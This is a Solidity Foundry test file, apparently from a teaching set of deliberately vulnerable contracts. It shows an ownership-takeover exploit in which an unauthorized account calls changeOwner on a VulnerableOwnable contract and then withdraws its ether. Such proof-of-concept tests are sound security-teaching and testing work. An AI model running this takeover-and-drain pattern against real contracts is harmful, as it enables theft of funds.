// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test} from "forge-std/Test.sol";
import {VulnerableOwnable} from "../../src/access-control/VulnerableOwnable.sol";

contract OwnershipEscalationTest is Test {
    VulnerableOwnable public target;

    address public alice;
    address public bob;

    function setUp() public {
        alice = makeAddr("alice");
        bob = makeAddr("bob");

        vm.prank(alice);
        target = new VulnerableOwnable();

        vm.deal(address(target), 10 ether);
    }

    function test_UnauthorizedUserCanBecomeOwnerAndWithdraw() public {
        assertEq(target.owner(), alice);

        // Bob takes ownership without Alice's permission.
        vm.prank(bob);
        target.changeOwner(bob);

        assertEq(target.owner(), bob);

        // Bob now passes the owner check.
        vm.prank(bob);
        target.withdraw(payable(bob), 10 ether);

        assertEq(bob.balance, 10 ether);
        assertEq(address(target).balance, 0);
    }
}